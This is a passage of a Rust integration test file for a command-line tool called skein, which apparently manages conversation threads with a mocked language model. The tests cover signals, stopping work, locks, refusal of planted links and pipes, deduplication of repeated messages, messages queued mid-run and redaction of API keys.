        assert_eq!(t.last_call_unanswered(), question == "HANG", "a request that was sent may count");
        assert_eq!(fs::read(h.thread(&name).join("live")).unwrap(), b"");
        let o = h.skein("one", &["stop", &name]);
        assert!(o.status.code() == Some(1) && text(&o.stderr) == "skein: nothing was running\n", "{o:?}");
        // It goes on with new words.
        assert!(h.skein("one", &["reply", &name, "go on"]).status.success());
    }
    // In the shell a Ctrl-C has its own exit code.
    let c = h.command("one", &["ask", "HANG"]).spawn().unwrap();
    let asked = m.asked();
    while m.asked() == asked {
        thread::sleep(Duration::from_millis(5));
    }
    thread::sleep(Duration::from_millis(100));
    unsafe { libc::kill(c.id() as libc::pid_t, libc::SIGINT) };
    let o = c.wait_with_output().unwrap();
    assert_eq!(o.status.code(), Some(130), "{o:?}");
}

/// The same in a script as in a terminal: a signal that asks ends the work, and going away does not.
#[test]
fn a_script_can_end_the_work_and_cannot_lose_it() {
    let m = Model::new(10, Duration::from_millis(100));
    let h = Home::new(&m);
    let sh = |script: &str| {
        let mut c = Command::new("/bin/sh");
        c.args(["-c", script]).env("HOME", &h.0).env("SKEIN", env!("CARGO_BIN_EXE_skein")).current_dir(h.0.join("one"));
        c.stdin(Stdio::null()).output().unwrap()
    };
    let begun = |name: &str| {
        while !h.thread(name).join(journal::FILE).is_file() {
            thread::sleep(Duration::from_millis(2));
        }
        h.until(name, "working");
    };
    // SIGTERM, from whoever watches the time.
    let o = sh("timeout 1 \"$SKEIN\" ask -n late HANG; echo $?");
    assert_eq!(text(&o.stdout), "124\n", "{o:?}");
    assert!(text(&o.stderr).ends_with("skein: stopped; try: skein retry late\n"), "{o:?}");
    assert_eq!(
        (h.state("late")["state"].as_str(), h.state("late")["detail"].as_str()),
        (Some("stopped"), Some("you stopped it"))
    );
    let mut c = h.command("one", &["ask", "-n", "asked", "HANG"]).spawn().unwrap();
    begun("asked");
    unsafe { libc::kill(c.id() as libc::pid_t, libc::SIGTERM) };
    assert_eq!(c.wait().unwrap().code(), Some(130));
    assert_eq!(h.state("asked")["state"], "stopped");

    // Its reader goes: it says so at once, and the work ends as it would have.
    let began = Instant::now();
    let o = sh("\"$SKEIN\" ask -n unread hello | true");
    assert!(began.elapsed() < Duration::from_millis(900), "{:?}", began.elapsed());
    assert!(
        text(&o.stderr).ends_with("skein: nobody reads the answer, and the work goes on; try: skein show -f unread\n"),
        "{o:?}"
    );
    // One that takes a line and leaves has what it wanted.
    let o = sh("\"$SKEIN\" ask -n first hello | head -1");
    assert_eq!(text(&o.stdout).trim_end(), whole(10).trim_end(), "{o:?}");
    // Killed, or hung up on.
    for (name, signal) in [("killed", libc::SIGKILL), ("hung-up", libc::SIGHUP)] {
        let mut c = h.command("one", &["ask", "-n", name, "hello"]).spawn().unwrap();
        begun(name);
        unsafe { libc::kill(c.id() as libc::pid_t, signal) };
        c.wait().unwrap();
    }
    for name in ["unread", "first", "killed", "hung-up"] {
        assert_eq!(h.until(name, "finished")["answer"], whole(10).as_str(), "{name}");
        assert_eq!(h.records(name).iter().filter(|r| matches!(r, Record::Intent { .. })).count(), 1, "{name}");
    }
}

/// A worker is frozen while it is asked to stop, then killed, and other work begins in the thread.
#[test]
fn a_stop_never_reaches_work_that_began_later() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["HANG"]);
    let first = h.worker(&name);
    unsafe { libc::kill(first, libc::SIGSTOP) };
    let stop = h.command("one", &["stop", &name]).spawn().unwrap();
    thread::sleep(Duration::from_millis(200));
    unsafe { libc::kill(first, libc::SIGKILL) };
    assert!(stop.wait_with_output().unwrap().status.success(), "the one that was meant has ended");
    // Killed: no lock, no worker, and what it had been writing is nobody's.
    assert_eq!(skein::follow::worker(&h.thread(&name)).unwrap(), None);
    assert_eq!(h.state(&name)["state"], "stopped");
    assert!(h.skein("one", &["reply", "-d", &name, "HANG again"]).status.success());
    let second = h.worker(&name);
    assert_ne!(first, second);
    thread::sleep(Duration::from_millis(300));
    assert_eq!((h.state(&name)["state"].as_str(), h.worker(&name)), (Some("working"), second));

    // Many windows can stop it at once, and that is one stop.
    let stops: Vec<Child> = (0..8).map(|_| h.command("one", &["stop", &name]).spawn().unwrap()).collect();
    for s in stops {
        // Whoever comes when it has ended is told so.
        let o = s.wait_with_output().unwrap();
        assert!(o.status.success() || text(&o.stderr) == "skein: nothing was running\n", "{o:?}");
    }
    assert_eq!(h.state(&name)["detail"], "you stopped it");
    assert_eq!(h.records(&name).iter().filter(|r| matches!(r, Record::End { .. })).count(), 1);
}

/// Between a writer who cannot be named and the next one a stop would have to guess.
#[test]
fn a_writer_without_a_name_is_not_stopped_and_not_waited_for() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    let held = skein::durability::ExclusiveLock::try_acquire(&h.thread(&name).join("writer.lock")).unwrap().unwrap();
    let began = Instant::now();
    let o = h.skein("one", &["stop", &name]);
    assert!(o.status.code() == Some(1) && text(&o.stderr).contains("cannot be asked to stop"), "{o:?}");
    assert!(began.elapsed() < Duration::from_secs(1), "it does not wait for whoever comes next");
    drop(held);
}

#[test]
fn whoever_writes_in_an_attended_thread_has_a_name() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    let dir = h.thread(&name);
    let named = || skein::follow::worker(&dir).unwrap().is_some();
    let mut seen = 0;
    for _ in 0..12 {
        let mut c =
            h.command("one", &["reply", &name, "more"]).stdout(Stdio::null()).stderr(Stdio::null()).spawn().unwrap();
        while c.try_wait().unwrap().is_none() {
            // Looked at before and after, so that beginning and ending in between do not count.
            let (before, writes, after) = (named(), journal::in_use(&dir).unwrap(), named());
            assert!(!writes || before || after);
            seen += u32::from(writes);
        }
    }
    assert!(seen > 0);
}

/// Whoever waits for a pipe to end is not kept waiting by work that was left behind.
#[test]
fn work_that_was_left_holds_nothing_of_its_caller() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let began = Instant::now();
    let mut c = Command::new("/bin/sh");
    c.args(["-c", "exec 7>&1; \"$0\" ask -d -n far HANG >/dev/null 2>&1", env!("CARGO_BIN_EXE_skein")]);
    let o = c.env("HOME", &h.0).current_dir(h.0.join("one")).stdin(Stdio::null()).output().unwrap();
    assert!(o.status.success() && began.elapsed() < Duration::from_secs(10), "{o:?}");
    assert_eq!(h.state("far")["state"], "working");
    assert!(h.skein("one", &["stop", "far"]).status.success());
}

/// However early it is stopped, it says so, and what was never sent is not in doubt.
#[test]
fn a_stop_right_after_the_start_is_not_lost() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    for i in 0..12 {
        let name = h.leave(&["HANG"]);
        thread::sleep(Duration::from_millis(i));
        let o = h.skein("one", &["stop", &name]);
        assert!(o.status.success(), "{o:?}");
        let r = h.records(&name);
        assert!(matches!(r.last(), Some(Record::End { why: journal::Why::Stopped, .. })), "{r:?}");
        assert!(r.iter().filter(|r| matches!(r, Record::Intent { .. })).count() <= 1);
    }
}

#[test]
fn a_live_file_that_is_another_file_is_not_touched() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    let (mine, live) = (h.0.join("mine"), h.thread(&name).join("live"));
    fs::write(&mine, "precious").unwrap();
    let asked = m.asked();
    for hard in [false, true] {
        fs::remove_file(&live).unwrap();
        if hard { fs::hard_link(&mine, &live) } else { std::os::unix::fs::symlink(&mine, &live) }.unwrap();
        assert_eq!(h.skein("one", &["reply", &name, "more"]).status.code(), Some(2));
        assert_eq!(fs::read_to_string(&mine).unwrap(), "precious");
    }
    assert_eq!(m.asked(), asked);
}

/// A thread folder from elsewhere can hold links. Whoever has the file they lead to is left alone.
#[test]
fn a_stop_never_reaches_whoever_holds_a_planted_file() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let idle = name_in(&h.skein("one", &["ask", "hi"]));
    let other = h.leave(&["HANG"]);
    h.worker(&other);
    let link = |file: &str, hard: bool| {
        let (from, to) = (h.thread(&other).join(file), h.thread(&idle).join(file));
        fs::remove_file(&to).unwrap();
        if hard { fs::hard_link(from, to) } else { std::os::unix::fs::symlink(from, to) }.unwrap();
    };
    for (lock_too, hard) in [(false, false), (true, false), (true, true)] {
        link("live", hard);
        if lock_too {
            link("writer.lock", hard);
        }
        let o = h.skein("one", &["stop", &idle]);
        assert!(!o.status.success() && text(&o.stderr).contains("cannot be told"), "{o:?}");
        for file in ["live", "writer.lock"].iter().filter(|_| hard) {
            fs::remove_file(h.thread(&idle).join(file)).unwrap();
        }
        assert_eq!(h.state(&other)["state"], "working");
    }
    assert!(h.skein("one", &["stop", &other]).status.success());
}

/// Nor do pipes in its place hold anybody up.
#[test]
fn a_planted_pipe_is_refused_and_not_waited_for() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    for file in ["live", "writer.lock"] {
        let f = h.thread(&name).join(file);
        fs::remove_file(&f).unwrap();
        assert!(Command::new("mkfifo").arg(&f).status().unwrap().success());
    }
    let began = Instant::now();
    for args in [&["stop", &name][..], &["list"], &["reply", &name, "more"]] {
        h.skein("one", args);
    }
    assert!(began.elapsed() < Duration::from_secs(5));
    assert_eq!(m.asked(), 1);
}

/// A backup that shares its files with the original can still be looked at, and says how to go on.
#[test]
fn a_thread_with_hard_links_can_be_read() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    for file in ["live", "writer.lock", journal::FILE] {
        fs::hard_link(h.thread(&name).join(file), h.0.join(file)).unwrap();
    }
    assert_eq!(h.state(&name)["state"], "finished");
    let o = h.skein("one", &["show", "-fl", &name]);
    assert!(o.status.success() && text(&o.stdout).contains(PIECE), "{o:?}");
    let e = text(&h.skein("one", &["reply", &name, "more"]).stderr);
    assert!(e.ends_with(&format!("; try: skein fork {name}\n")), "{e}");
    let o = h.skein("one", &["fork", &name]);
    assert!(o.status.success(), "{o:?}");
}

/// A worker takes his name first and the thread second. A stop in between reaches him.
#[test]
fn a_worker_that_is_just_starting_can_be_stopped() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    let other = h.leave(&["HANG"]);
    let pid = h.worker(&other);
    // As it is in between: a name, and nobody writes in the thread.
    fs::remove_file(h.thread(&name).join("live")).unwrap();
    fs::rename(h.thread(&other).join("live"), h.thread(&name).join("live")).unwrap();
    assert_eq!(h.worker(&name), pid);
    let o = h.skein("one", &["stop", &name]);
    assert!(o.status.success(), "{o:?}");
    assert_eq!(h.state(&other)["state"], "stopped");
}

/// Its reader was slow, and other work began before he had read to the end.
#[test]
fn a_slow_follower_does_not_say_that_it_is_over() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    // More than a pipe holds.
    let o = h.piped(&["ask", "q"], &[b'x'; 1024 * 1024]);
    let name = name_in(&o);
    let mut w = h.command("one", &["show", "-fj", &name]).spawn().unwrap();
    thread::sleep(Duration::from_millis(300));
    assert!(h.skein("one", &["reply", "-d", &name, "HANG"]).status.success());
    let mut lines =
        BufReader::new(w.stdout.take().unwrap()).lines().map(|l| serde_json::from_str::<Value>(&l.unwrap()).unwrap());
    let state = lines
        .find(|l| l["event"] == "said" && l["text"] == "HANG")
        .and_then(|_| lines.find(|l| l["event"] == "state"))
        .unwrap();
    assert_eq!(state["state"], "working");
    assert!(h.skein("one", &["stop", &name]).status.success());
    assert_eq!(lines.last().unwrap()["state"], "stopped");
    w.wait().unwrap();
}

/// Append a record as a run would have that was killed right after it.
fn add(h: &Home, name: &str, record: &Record) {
    let file = h.thread(name).join(journal::FILE);
    let raw = fs::read_to_string(&file).unwrap();
    let last = raw.trim_end().rsplit(' ').next().unwrap();
    let mut record = serde_json::to_value(record).unwrap();
    record["at"] = json!(1);
    let (record, seq) = (record.to_string(), h.records(name).len() + 1);
    let sha = skein::durability::sha256_hex(format!("HJNL2|{seq}|{last}|{record}").as_bytes());
    fs::write(&file, format!("{raw}HJNL2 {seq} {} {last} {sha}\n{record}\nEND {sha}\n", record.len())).unwrap();
    let _ = fs::remove_dir_all(h.0.join(".local/state/skein/anchors"));
}

/// Another run was killed right after it had changed what the thread goes by.
#[test]
fn a_change_nobody_has_seen_is_not_passed_over() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    let seen = h.state(&name)["records"].to_string();
    let Some(Record::Terms(mut terms)) = h.records(&name).into_iter().find(|r| matches!(r, Record::Terms(_))) else {
        panic!()
    };
    terms.route.name = "other".to_string();
    terms.route.billing = skein::config::Billing::Metered;
    add(&h, &name, &Record::Terms(terms));
    let o = h.more(&name, &seen, "more");
    assert!(o.status.code() == Some(2) && text(&o.stderr).contains("since you looked"), "{o:?}");
    assert_eq!(m.asked(), 1);
}

/// It was killed while it renewed the sign-in, which is no event. Whoever looks again can go on.
#[test]
fn a_record_that_is_no_event_does_not_block_the_next_question() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = name_in(&h.skein("one", &["ask", "hi"]));
    add(
        &h,
        &name,
        &Record::Say {
            text: "and?".into(),
            by: Some(journal::Speaker::Owner),
            piped: None,
            pictures: Vec::new(),
            note: None,
            with: Vec::new(),
            offers: Vec::new(),
            after: None,
        },
    );
    add(
        &h,
        &name,
        &Record::Intent {
            id: "x-renewal".into(),
            effect: journal::Effect::Renewal { url: "https://example.invalid".into() },
        },
    );
    let seen = h.state(&name)["records"].to_string();
    assert_eq!(seen, h.records(&name).len().to_string());
    let o = h.more(&name, &seen, "more");
    assert!(o.status.success(), "{o:?}");
    h.until(&name, "finished");
    assert_eq!(m.asked(), 2);
}

#[test]
fn other_piped_text_is_another_request() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let ask = |t: &[u8]| h.piped(&["ask", "-d", "--after", "0", "-n", "x", "Summarize"], t);
    assert!(ask(b"one").status.success() && ask(b"one").status.success());
    let o = ask(b"two");
    assert!(o.status.code() == Some(2) && text(&o.stderr).contains("already a thread called"), "{o:?}");
    h.until("x", "finished");
    assert_eq!(m.asked(), 1);
}

#[test]
fn the_same_request_counts_once() {
    let m = Model::new(3, Duration::from_millis(50));
    let h = Home::new(&m);
    let taken = |o: Output, name: &str| assert!(o.status.success() && text(&o.stdout).trim() == name, "{o:?}");
    taken(h.begin("what-this-is", "What is this?"), "what-this-is");
    taken(h.begin("what-this-is", "What is this?"), "what-this-is");
    let s = h.until("what-this-is", "finished");
    taken(h.begin("what-this-is", "What is this?"), "what-this-is");
    assert_eq!(s["folder"], h.0.join("one").to_str().unwrap());
    // Another question by a name that is in use is not mixed up with it.
    let o = h.begin("what-this-is", "And this?");
    assert!(o.status.code() == Some(2) && text(&o.stderr).contains("already a thread called"), "{o:?}");
    assert_eq!(m.asked(), 1);

    let seen = h.records("what-this-is").len().to_string();
    taken(h.more("what-this-is", &seen, "More."), "what-this-is");
    h.until("what-this-is", "finished");
    taken(h.more("what-this-is", &seen, "More."), "what-this-is");
    let o = h.more("what-this-is", &seen, "Something else.");
    assert!(o.status.code() == Some(2) && text(&o.stderr).contains("since you looked"), "{o:?}");
    assert_eq!(m.asked(), 2);
    let r = h.records("what-this-is");
    assert!(r.iter().all(|r| !matches!(r, Record::Say { by, .. } if *by != Some(journal::Speaker::Owner))));
    assert_eq!(r.iter().filter(|r| matches!(r, Record::Say { .. })).count(), 2);

    // Without words: the first one sends again, the second one finds that done.
    let name = name_in(&h.skein("one", &["ask", "FAIL"]));
    let seen = h.records(&name).len().to_string();
    let asked = m.asked();
    for _ in 0..2 {
        taken(h.skein("one", &["retry", "-d", "--after", &seen, &name]), &name);
        h.until(&name, "failed");
    }
    assert_eq!(m.asked(), asked + 1);

    // All at once. Whoever comes too early for an answer is refused, and nothing is sent twice.
    let asked = m.asked();
    let all: Vec<Child> = (0..12)
        .map(|_| {
            let mut c = h
                .command("one", &["ask", "-d", "--typed", "--after", "0", "-n", "crowd", "-"])
                .stdin(Stdio::piped())
                .spawn()
                .unwrap();
            c.stdin.take().unwrap().write_all(b"Now.").unwrap();
            c
        })
        .collect();
    let done: Vec<Output> = all.into_iter().map(|c| c.wait_with_output().unwrap()).collect();
    assert!(done.iter().any(|o| o.status.success()));
    assert!(done.iter().all(|o| o.status.success() || o.status.code() == Some(2)), "{done:?}");
    h.until("crowd", "finished");
    assert_eq!(m.asked(), asked + 1);
    assert_eq!(h.records("crowd").iter().filter(|r| matches!(r, Record::Say { .. })).count(), 1);

    for args in [
        &["ask", "--typed", "x"][..],
        &["ask", "--after", "0", "x"],
        &["ask", "--after", "3", "-n", "x", "x"],
        &["reply", "--after", "x", "crowd", "x"],
    ] {
        assert_eq!(h.skein("one", args).status.code(), Some(2), "{args:?}");
    }
}

/// Two processes can both find that nothing was asked yet. The second one to get the lock looks again.
#[test]
fn whoever_holds_the_lock_looks_again_whether_it_was_asked() {
    use skein::engine::{execute, CancelBoundary, CrashStep, Extras, Go, TAKEN_ALREADY};
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let cfg = json!({"route": {"base_url": m.url, "model": "mock", "billing": "local", "stream": true}}).to_string();
    let cfg = skein::config::SkeinConfig::parse_strict_json(&cfg).unwrap();
    let (dir, anchors) = (h.0.join("t"), h.0.join("anchors"));
    let once = |op: &str, words: &str| {
        let extras = Extras { anchors: Some(&anchors), after: Some(0), ..Extras::default() };
        execute(&cfg, op, Go::Say(words), Some(&dir), CrashStep::None, CancelBoundary::None, extras).map(|_| ())
    };
    // A program that another test starts holds a copy of every open lock of this process for a moment.
    let ask = |op: &str, words: &str| loop {
        match once(op, words) {
            Err(e) if e.starts_with("writer_locked") => thread::sleep(Duration::from_millis(5)),
            done => return done,
        }
    };
    assert_eq!(ask("a", "q"), Ok(()));
    assert_eq!(ask("b", "q"), Err(TAKEN_ALREADY.to_string()));
    let e = ask("c", "other").unwrap_err();
    assert!(e.contains("since you looked"), "{e}");
    assert_eq!(m.asked(), 1);
}

#[test]
fn work_that_is_under_way_is_not_disturbed_and_says_how_to_reach_it() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["HANG"]);
    let o = h.skein("one", &["retry", &name]);
    let e = text(&o.stderr);
    assert!(
        o.status.code() == Some(2)
            && e == format!("skein: another process is using this thread; try: skein show -f {name}\n"),
        "{e}"
    );
    assert!(h.skein("one", &["stop", &name]).status.success());
}

/// A provider may repeat the key, also in the middle of a text that is shown while it comes in.
#[test]
fn a_key_in_the_reply_is_not_shown_on_the_way_either() {
    use skein::follow::Live;
    use skein::http_client::Api;
    let dir = std::env::temp_dir().join(format!("skein-live-{}", std::process::id()));
    fs::create_dir_all(&dir).unwrap();
    let file = skein::follow::attend(&dir).unwrap();
    let mut live = Live::begin(Some(&file), "a", Some("sk-planted-key"), Api::Chat);
    let mut worst = String::new();
    for piece in ["your key is sk-pl", "anted", "-key, is it", " not?"] {
        live.hear(format!("data: {}\n", json!({"choices": [{"delta": {"content": piece}}]})).as_bytes());
        worst += &fs::read_to_string(dir.join("live")).unwrap_or_default();
    }
    assert!(worst.contains("your key is ") && !worst.contains("sk-p"), "{worst}");
    fs::remove_dir_all(&dir).unwrap();
}

// ---- said while it works ----

/// What each request ended with, by whom, and how many messages it had.
fn asked(m: &Model) -> Vec<Vec<String>> {
    let said = |v: &Value| v["content"].as_str().unwrap_or("").to_string();
    let users = |b: &Value| {
        let all = b["messages"].as_array().unwrap().iter();
        all.filter(|v| v["role"] == "user").map(said).collect()
    };
    m.seen.lock().unwrap().iter().map(users).collect()
}

fn waits_for(what: impl Fn() -> bool) {
    let began = Instant::now();
    while !what() {
        assert!(began.elapsed() < Duration::from_secs(20));
        thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn words_said_midway_are_read_before_the_next_step_or_after_the_work() {
    let m = Model::new(3, Duration::from_millis(150));
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 1"]);
    waits_for(|| h.records(&name).len() > 4);
    let later = h.piped(&["reply", "-d", "--typed", "--later", &name, "-"], b"and then?");
    let now = h.piped(&["reply", "-d", "--typed", &name, "-"], b"only the names");
    let never = h.skein("one", &["reply", "-d", &name, "forget it"]);
    assert!([&later, &now, &never].iter().all(|o| o.status.success() && text(&o.stdout) == "t\n"), "{later:?}{now:?}");
    let waiting = h.state(&name)["waiting"].clone();
    let texts: Vec<_> = waiting.as_array().unwrap().iter().map(|w| (w["text"].clone(), w["later"].clone())).collect();
    assert_eq!(json!(texts), json!([["and then?", true], ["only the names", false], ["forget it", false]]));
    // Taken back, it is never sent.
    let back = h.skein("one", &["unsend", &name]);
    assert_eq!(text(&back.stdout), "forget it\n");

    let s = h.until(&name, "finished");
    assert_eq!(s["waiting"], json!([]));
    let run = "RUN sleep 1".to_string();
    let (one, two) = ("only the names".to_string(), "and then?".to_string());
    assert_eq!(asked(&m), [vec![run.clone()], vec![run.clone(), one.clone()], vec![run, one, two]]);
    // One answer for the first two, another for the third, and nothing in between broke off.
    let log = text(&h.skein("one", &["show", "-j", &name]).stdout);
    let events: Vec<Value> = log.lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    let kinds: Vec<&str> = events.iter().map(|e| e["event"].as_str().unwrap()).collect();
    assert_eq!(kinds.iter().filter(|k| **k == "finished").count(), 2, "{kinds:?}");
    assert!(!kinds.contains(&"stopped") && !kinds.contains(&"failed"), "{kinds:?}");
    let midway: Vec<&Value> = events.iter().filter(|e| e["event"] == "said").map(|e| &e["midway"]).collect();
    assert_eq!(midway, [&json!(false), &json!(true), &json!(false)]);
    assert_eq!(h.skein("one", &["unsend", &name]).status.code(), Some(2));
}

#[test]
fn whoever_says_something_midway_hears_the_answer_to_it() {
    let m = Model::new(2, Duration::from_millis(100));
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 1"]);
    waits_for(|| h.records(&name).len() > 4);
    let o = h.skein("one", &["reply", &name, "briefly"]);
    assert!(o.status.success() && text(&o.stdout).contains(PIECE), "{o:?}");
    assert!(text(&o.stderr).contains("reads this before its next step"), "{o:?}");
    // Another model or folder is not slipped in under running work.
    let name = h.leave(&["-n", "u", "RUN sleep 1"]);
    waits_for(|| h.records(&name).len() > 4);
    let o = h.skein("one", &["reply", "-m", "other", &name, "x"]);
    assert!(!o.status.success() && h.state(&name)["waiting"] == json!([]), "{o:?}");
    h.until(&name, "finished");
    // Where nothing works, it is an ordinary reply.
    let o = h.skein("one", &["reply", "--later", &name, "now?"]);
    assert!(o.status.success() && asked(&m).last().unwrap().last().unwrap() == "now?", "{o:?}");
}

/// A stop is a stop: what waits is not read until he goes on, and it is not lost either.
#[test]
fn what_waits_outlives_a_stop_and_a_crash() {
    let m = Model::new(2, Duration::from_millis(50));
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "HANG"]);
    waits_for(|| m.asked() == 1 && m.first.lock().unwrap().is_some());
    for (option, words) in [("-d", "one"), ("--later", "two")] {
        assert!(h.skein("one", &["reply", "-d", option, &name, words]).status.success());
    }
    let o = h.skein("one", &["stop", &name]);
    assert!(o.status.success() && text(&o.stderr).contains("2 of your messages were not read"), "{o:?}");
    let s = h.until(&name, "stopped");
    assert_eq!((s["waiting"].as_array().unwrap().len(), m.asked()), (2, 1), "{s}");
    // As if a worker had died after taking the first, before it was on record.
    let first = h.thread(&name).join("notes").join(s["waiting"][0]["id"].as_str().unwrap());
    fs::rename(&first, first.with_extension("taken")).unwrap();
    assert_eq!(h.state(&name)["waiting"], s["waiting"], "it still counts");
    assert!(h.skein("one", &["reply", &name, "go on"]).status.success());
    h.until(&name, "finished");
    let all = asked(&m);
    assert_eq!(all[1..], [vec!["HANG", "one", "go on"], vec!["HANG", "one", "go on", "two"]]);
    // And after it was on record it is not said twice.
    let id = first.file_name().unwrap().to_str().unwrap();
    fs::write(first.with_extension("taken"), json!({"text": "one", "later": false}).to_string()).unwrap();
    assert!(h.skein("one", &["reply", &name, "more"]).status.success());
    assert_eq!(asked(&m).last().unwrap(), &["HANG", "one", "go on", "two", "more"], "{id}");
}

/// Words that arrive just as the work ends are read by one side or the other, once.
#[test]
fn no_words_fall_between_the_end_of_the_work_and_the_next_question() {
    let m = Model::new(1, Duration::from_millis(1));
    let h = Home::new(&m);
    h.leave(&["-n", "t", "start"]);
    let all: Vec<String> = (0..60).map(|n| format!("words {n}")).collect();
    for (n, words) in all.iter().enumerate() {
        thread::sleep(Duration::from_millis(n as u64 % 13));
        let said = || h.skein("one", &["reply", "-d", "t", words]);
        // A worker that is just beginning or ending refuses, and then nothing was taken.
        waits_for(|| said().status.success());
    }
    waits_for(|| h.state("t")["state"] == "finished" && h.state("t")["waiting"] == json!([]));
    let said: Vec<String> = h
        .records("t")
        .into_iter()
        .filter_map(|r| if let Record::Say { text, .. } = r { Some(text) } else { None })
        .collect();
    assert_eq!(said[0], "start");
    assert_eq!(said[1..], all[..]);
}

/// Whoever follows sees a command while it runs, and not once it is done.
#[test]
fn a_command_is_told_when_it_begins() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 3"]);
    let mut f = h.command("one", &["show", "-fj", &name]).spawn().unwrap();
    let mut lines = BufReader::new(f.stdout.take().unwrap()).lines();
    assert!(lines.any(|l| l.unwrap().contains("\"event\":\"tool\"")));
    assert!(!h.records(&name).iter().any(|r| matches!(r, Record::Receipt { outcome: journal::Outcome::Tool(_), .. })));
    drop(lines);
    let _ = (f.kill(), f.wait());
    h.until(&name, "finished");
}

/// It is a new question: what he has changed or withdrawn meanwhile holds for it.
#[test]
fn a_question_for_later_goes_by_the_settings_of_its_own_time() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 1"]);
    waits_for(|| h.records(&name).len() > 4);
    let o = h.skein("one", &["reply", "-d", "--accept-unknown-cost", &name, "x"]);
    assert!(!o.status.success() && h.state(&name)["waiting"] == json!([]), "{o:?}");
    let o = h.skein("one", &["reply", "-d", "--later", &name, "and then?"]);
    assert!(o.status.success(), "{o:?}");
    // The role loses its route.
    let role = json!({"routes": ["other"], "system_prompt": "Be brief.", "view": {"read": ["."]}});
    h.write("roles/look.json", &role);
    let s = h.until(&name, "failed");
    assert!(s["detail"].as_str().unwrap().contains("mock") && s["waiting"][0]["text"] == "and then?", "{s}");
    assert_eq!(m.asked(), 2, "the question before that was answered, and this one not sent");
    // Allowed again, it goes on by the command that the thread names.
    h.role("Be brief.", &["."]);
    assert_eq!(s["go_on"], json!("skein retry t"));
    assert!(h.skein("one", &["retry", &name]).status.success());
    assert_eq!(asked(&m).last().unwrap().last().unwrap(), "and then?");
}

#[test]
fn the_same_words_sent_twice_midway_count_once() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "hello"]);
    let after = h.until(&name, "finished")["records"].to_string();
    // The first begins the work, and the second arrives while it goes on.
    assert!(h.more(&name, &after, "RUN sleep 1").status.success());
    assert!(h.more(&name, &after, "RUN sleep 1").status.success());
    waits_for(|| h.records(&name).len() > 11);
    let now = h.records(&name).len().to_string();
    assert!(h.more(&name, &now, "briefly").status.success() && h.more(&name, &now, "briefly").status.success());
    h.until(&name, "finished");
    assert_eq!(asked(&m).last().unwrap(), &["hello", "RUN sleep 1", "briefly"]);
}

fn times(h: &Home, name: &str, words: &str) -> usize {
    h.records(name).iter().filter(|r| matches!(r, Record::Say { text, .. } if text == words)).count()
}

#[test]
fn the_same_words_sent_at_one_moment_count_once() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 4"]);
    waits_for(|| h.records(&name).len() > 4);
    let now = h.records(&name).len().to_string();
    let args = ["reply", "-d", "--later", "--after", &now, &name, "and then?"];
    let all: Vec<Child> = (0..8).map(|_| h.command("one", &args).stdin(Stdio::null()).spawn().unwrap()).collect();
    for mut one in all {
        assert!(one.wait().unwrap().success());
    }
    waits_for(|| h.state(&name)["waiting"] == json!([]) && h.state(&name)["state"] == "finished");
    assert_eq!((times(&h, &name, "and then?"), m.asked()), (1, 3), "two requests for the command, one for this");
}

/// The second comes while the first begins to work and has nothing on record yet.
#[test]
fn the_same_words_sent_while_the_work_begins_count_once() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "hello"]);
    h.until(&name, "finished");
    for n in 0..40u64 {
        let (now, words) = (h.records(&name).len().to_string(), format!("and {n}?"));
        let args = ["reply", "-d", "--after", &now, &name, &words];
        let mut first = h.command("one", &args).stdin(Stdio::null()).spawn().unwrap();
        thread::sleep(Duration::from_millis(n % 20));
        let second = h.skein("one", &args);
        assert!(first.wait().unwrap().success() && second.status.success(), "{second:?}");
        waits_for(|| h.state(&name)["waiting"] == json!([]) && h.state(&name)["state"] == "finished");
        assert_eq!((times(&h, &name, &words), m.asked() as u64), (1, n + 2), "{n}");
    }
}

/// Whoever says it again, having seen more, means it.
#[test]
fn the_same_words_said_twice_on_purpose_count_twice() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 4"]);
    waits_for(|| h.records(&name).len() > 5);
    let now = h.records(&name).len();
    for after in [now - 1, now, now] {
        let o = h.skein("one", &["reply", "-d", "--later", "--after", &after.to_string(), &name, "next"]);
        assert!(o.status.success(), "{o:?}");
    }
